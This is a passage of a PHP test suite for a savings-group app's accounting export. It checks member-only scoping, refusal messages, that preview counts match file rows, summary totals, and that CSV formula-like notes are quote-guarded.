        }
    }
    bn_assert_same('[TEST] WbAnn (' . $c->ann . ')', bn_xw_filter(bn_xw_summary($book), 'Member'),
        'member Summary: forced to own uid');

    // No other person's id or name anywhere in any part, nor in the CSV.
    $csv = bn_xs_download('export_workbook', $c->ann, $g + ['format' => 'csv'], 'member csv')['bytes'];
    $own = bn_xs_download('export_workbook', $c->ann, $g + ['uid' => $c->ann], 'member own uid')['bytes'];
    $all = implode("\n", bn_zip_read($file['bytes'])) . "\n" . $csv . "\n" . implode("\n", bn_zip_read($own));
    foreach ([$c->ben, $c->cat, $c->chair, 'WbBen', 'WbCat', 'WbChair', 'LN-WB', 'first time'] as $foreign) {
        bn_assert_true(strpos($all, $foreign) === false, "member files: no trace of {$foreign}");
    }
    bn_assert_true(strpos($all, $c->ann) !== false, 'member files: own uid present');
});

bn_test('export_workbook_and_preview_scope_refusals', function () use ($bnXw) {
    $c = bn_xw_ctx($bnXw);
    $g = ['groupId' => $c->groupId];
    foreach (['export_workbook', 'export_preview'] as $fn) {
        foreach (['xlsx', 'csv'] as $format) {
            $env = bn_xs_refused($fn, $c->ann, $g + ['uid' => $c->ben, 'format' => $format], 403,
                "{$fn} {$format}: member foreign uid");
            bn_assert_same('You may only export your own records.', $env['error'] ?? null, "{$fn}: 403 message");
        }
        $env = bn_xs_refused($fn, $c->chair, $g + ['uid' => 'test_not_a_member'], 404, "{$fn}: admin unknown uid");
        bn_assert_same('That member is not in this group.', $env['error'] ?? null, "{$fn}: 404 message");
        bn_xs_refused($fn, $c->outsider, $g, 403, "{$fn}: a non-member");
        bn_xs_refused($fn, $c->chair, $g + ['status' => 'unpaid'], 422, "{$fn}: bad status");
        bn_xs_refused($fn, $c->chair, $g + ['from' => '2025-03-02', 'to' => '2025-03-01'], 422, "{$fn}: from > to");
    }
});

bn_test('export_preview_counts_equal_the_file_rows', function () use ($bnXw) {
    $c = bn_xw_ctx($bnXw);
    $g = ['groupId' => $c->groupId];
    $cases = [
        'admin all' => [$c->chair, [], ['Contributions' => 5, 'Loans' => 2, 'Repayments' => 2, 'Penalties' => 2,
            'Payouts and Exits' => 4, 'Members' => 4]],
        'admin dates' => [$c->chair, ['from' => '2025-02-01', 'to' => '2025-03-15'], ['Contributions' => 2,
            'Loans' => 1, 'Repayments' => 2, 'Penalties' => 1, 'Payouts and Exits' => 0, 'Members' => 4]],
        'admin uid Ben' => [$c->chair, ['uid' => $c->ben], ['Contributions' => 2, 'Loans' => 1, 'Repayments' => 1,
            'Penalties' => 1, 'Payouts and Exits' => 1, 'Members' => 1]],
        'admin status' => [$c->chair, ['status' => 'approved'], ['Contributions' => 3, 'Loans' => 2,
            'Repayments' => 2, 'Penalties' => 2, 'Payouts and Exits' => 4, 'Members' => 4]],
        'admin type penalty' => [$c->chair, ['type' => 'penalty'], ['Penalties' => 2]],
        'admin types' => [$c->chair, ['type' => 'service_fee,loan_repayment'], ['Contributions' => 1, 'Loans' => 2,
            'Repayments' => 2]],
        'member all' => [$c->ann, [], ['Contributions' => 3, 'Loans' => 1, 'Repayments' => 1, 'Penalties' => 1,
            'Payouts and Exits' => 2]],
        'member from' => [$c->ann, ['from' => '2025-02-01'], ['Contributions' => 2, 'Loans' => 0, 'Repayments' => 1,
            'Penalties' => 1, 'Payouts and Exits' => 1]],
    ];
    foreach ($cases as $label => [$uid, $get, $want]) {
        $preview = bn_call('export_preview', $uid, $g + $get, [], 200, "{$label} preview");
        $wantList = [];
        foreach ($want as $name => $n) {
            $wantList[] = ['name' => $name, 'rows' => $n];
        }
        bn_assert_same($wantList, $preview['sheets'], "{$label}: preview counts");
        $book = bn_xw_book(bn_xs_download('export_workbook', $uid, $g + $get, "{$label} xlsx")['bytes']);
        bn_assert_same($preview['sheets'], bn_xw_counts($book), "{$label}: preview = xlsx rows");
        $csv = bn_xw_csv_sections(bn_xs_download('export_workbook', $uid, $g + $get + ['format' => 'csv'],
            "{$label} csv")['bytes']);
        bn_assert_same($preview['sheets'], bn_xw_counts($csv), "{$label}: preview = csv rows");
        $summaryRows = [];
        foreach (bn_xw_summary($book) as $r) {
            if ($r[1] === 'Rows') {
                $summaryRows[] = ['name' => $r[0], 'rows' => (int) $r[3]];
            }
        }
        bn_assert_same($preview['sheets'], $summaryRows, "{$label}: Summary row counts = preview");
    }

    // Cycle presets: the current cycle first, then the distinct payout windows (2025 window not repeated).
    $preview = bn_call('export_preview', $c->ann, $g, [], 200, 'cycles');
    bn_assert_same([
        ['label' => 'Current cycle: 2025-01-01 to 2025-12-31', 'from' => '2025-01-01', 'to' => '2025-12-31',
            'current' => true],
        ['label' => 'Cycle: 2024-01-01 to 2024-12-31', 'from' => '2024-01-01', 'to' => '2024-12-31',
            'current' => false],
    ], $preview['cycles'], 'cycle presets');
});

bn_test('export_workbook_summary_echoes_the_filters', function () use ($bnXw) {
    $c = bn_xw_ctx($bnXw);
    $get = ['groupId' => $c->groupId, 'from' => '2025-01-01', 'to' => '2025-06-30', 'uid' => $c->ann,
        'type' => 'monthly_contribution,penalty', 'status' => 'approved'];
    $book = bn_xw_book(bn_xs_download('export_workbook', $c->chair, $get, 'echo xlsx')['bytes']);
    bn_assert_same(['Summary', 'Contributions', 'Penalties'], array_keys($book), 'echo: type limits the sheets');
    $s = bn_xw_summary($book);
    bn_assert_same('2025-01-01', bn_xw_filter($s, 'From'), 'echo From');
    bn_assert_same('2025-06-30', bn_xw_filter($s, 'To'), 'echo To');
    bn_assert_same('[TEST] WbAnn (' . $c->ann . ')', bn_xw_filter($s, 'Member'), 'echo Member');
    bn_assert_same('monthly_contribution, penalty', bn_xw_filter($s, 'Type'), 'echo Type');
    bn_assert_same('approved', bn_xw_filter($s, 'Status'), 'echo Status');
    bn_assert_same(3, count($book['Contributions']), 'echo: w1 + w2 only');
    $notes = implode(' ', array_map(fn ($r) => $r[2], array_filter($s, fn ($r) => $r[0] === 'Note')));
    bn_assert_true(strpos($notes, 'Rows with no date') !== false && strpos($notes, '"unpaid" contribution drops out')
        !== false, 'Summary carries the SC9 note');
    bn_assert_true(strpos($notes, 'recorded settlements only') !== false, 'Summary labels penalties as settlements');

    $preview = bn_call('export_preview', $c->chair, $get, [], 200, 'echo preview');
    bn_assert_same(['format' => 'xlsx', 'from' => '2025-01-01', 'to' => '2025-06-30', 'uid' => $c->ann,
        'memberName' => '[TEST] WbAnn', 'types' => ['monthly_contribution', 'penalty'], 'statuses' => ['approved']],
        $preview['filters'], 'preview filter echo');

    // A member with no uid: the echo shows the forced own uid; defaults read "All/Any".
    $s = bn_xw_summary(bn_xw_book(bn_xs_download('export_workbook', $c->ann, ['groupId' => $c->groupId],
        'member echo')['bytes']));
    bn_assert_same('Any date', bn_xw_filter($s, 'From'), 'member echo From');
    bn_assert_same('All types', bn_xw_filter($s, 'Type'), 'member echo Type');
    bn_assert_same('All statuses', bn_xw_filter($s, 'Status'), 'member echo Status');
    $preview = bn_call('export_preview', $c->ann, ['groupId' => $c->groupId], [], 200, 'member echo preview');
    bn_assert_same($c->ann, $preview['filters']['uid'], 'member preview: uid forced to own');
});

bn_test('export_workbook_summary_totals_equal_sheet_sums_in_minor_units', function () use ($bnXw) {
    $c = bn_xw_ctx($bnXw);
    $g = ['groupId' => $c->groupId];
    $expect = [
        'admin' => [$c->chair, [
            'Contributions|Total Amount Paid' => 7030, 'Contributions|Total Amount Due' => 12530,
            'Repayments|Total Amount' => 150010, 'Penalties|Total Paid' => 500, 'Penalties|Total Waived' => 300,
            'Payouts and Exits|Total Payout (gross)' => 21005, 'Payouts and Exits|Total Loan Offset' => 2000,
            'Payouts and Exits|Total Exit Settled Amount' => 30000,
        ]],
        'member' => [$c->ann, [
            'Contributions|Total Amount Paid' => 2030, 'Repayments|Total Amount' => 100010,
            'Penalties|Total Waived' => 0, 'Payouts and Exits|Total Payout (gross)' => 13005,
            'Payouts and Exits|Total Exit Settled Amount' => 0,
        ]],
    ];
    foreach ($expect as $label => [$uid, $known]) {
        $book = bn_xw_book(bn_xs_download('export_workbook', $uid, $g, "{$label} totals xlsx")['bytes']);
        $csv = bn_xw_csv_sections(bn_xs_download('export_workbook', $uid, $g + ['format' => 'csv'],
            "{$label} totals csv")['bytes']);
        $seen = [];
        $csvSummary = [];
        foreach (array_slice($csv['Summary'], 1) as $r) {
            $csvSummary[$r[0] . '|' . $r[1]] = $r[4];
        }
        foreach (bn_xw_summary($book) as [$section, $item, , , $total]) {
            if (strncmp($item, 'Total ', 6) !== 0) {
                continue;
            }
            $header = substr($item, 6);
            $rows = $book[$section] ?? null;
            bn_assert_true(is_array($rows), "{$label}: {$section} sheet exists");
            $col = array_search($header, $rows[0], true);
            bn_assert_true(is_string($col), "{$label}: {$section} has column {$header}");
            $sum = 0;
            foreach (array_slice($rows, 1) as $r) {
                if (isset($r[$col]) && $r[$col] !== '') {
                    $sum += money_to_minor($r[$col]);
                }
            }
            bn_assert_same($sum, money_to_minor((string) $total), "{$label}: {$section} {$item} = sum of rows");
            bn_assert_same((string) $total, $csvSummary[$section . '|' . $item] ?? null,
                "{$label}: csv Summary {$section} {$item} = xlsx");
            $seen[$section . '|' . $item] = money_to_minor((string) $total);
        }
        foreach ($known as $key => $minor) {
            bn_assert_same($minor, $seen[$key] ?? null, "{$label}: {$key} = {$minor} minor");
        }
    }
});

bn_test('export_workbook_csv_is_one_file_with_a_section_per_sheet', function () use ($bnXw) {
    $c = bn_xw_ctx($bnXw);
    $file = bn_xs_download('export_workbook', $c->chair, ['groupId' => $c->groupId, 'format' => 'csv'], 'admin csv');
    bn_assert_same('text/csv; charset=utf-8', $file['mime'], 'csv mime');
    bn_assert_true(preg_match('/^accounting-[A-Za-z0-9_-]+-\d{4}-\d{2}-\d{2}\.csv$/', $file['filename']) === 1,
        'csv filename');
    $sections = bn_xw_csv_sections($file['bytes']);
    bn_assert_same(['Summary', 'Contributions', 'Loans', 'Repayments', 'Penalties', 'Payouts and Exits', 'Members'],
        array_keys($sections), 'csv: one section per sheet, Members for the admin');
    bn_assert_same(['Section', 'Item', 'Value', 'Rows', 'Total'], $sections['Summary'][0], 'csv: Summary header');
    $notes = array_column($sections['Contributions'], 11);
    bn_assert_true(in_array("'" . BN_XS_FORMULA, $notes, true), 'csv: formula note guarded with a quote');
    bn_assert_true(!in_array(BN_XS_FORMULA, $notes, true), 'csv: formula never raw');
    $px = $sections['Payouts and Exits'];
    bn_assert_same(['Source', 'Member', 'Cycle Start', 'Cycle End', 'Status', 'Payout (gross)', 'Loan Offset',
        'Exit Settled Amount', 'Exit Loan Written Off', 'Settled On', 'Member ID'], $px[0], 'payouts header');
    bn_assert_true(in_array(['Cycle payout', '[TEST] WbAnn', '2025-01-01', '2025-12-31', 'settled', '120.00', '20.00',
        '', '', '2025-12-31 12:00:00', $c->ann], $px, true), 'csv: Ann payout with loan offset next to gross');
    bn_assert_true(in_array(['Member exit', '[TEST] WbCat', '', '', 'exit: resigned', '', '', '300.00', '0.00',
        '2025-06-30 09:00:00', $c->cat], $px, true), 'csv: Cat exit settlement');
    $pen = $sections['Penalties'];
    bn_assert_same(['Settled: paid', 'Settled: waived'], array_column(array_slice($pen, 1), 3),
        'csv: penalties labelled as settlements');
});
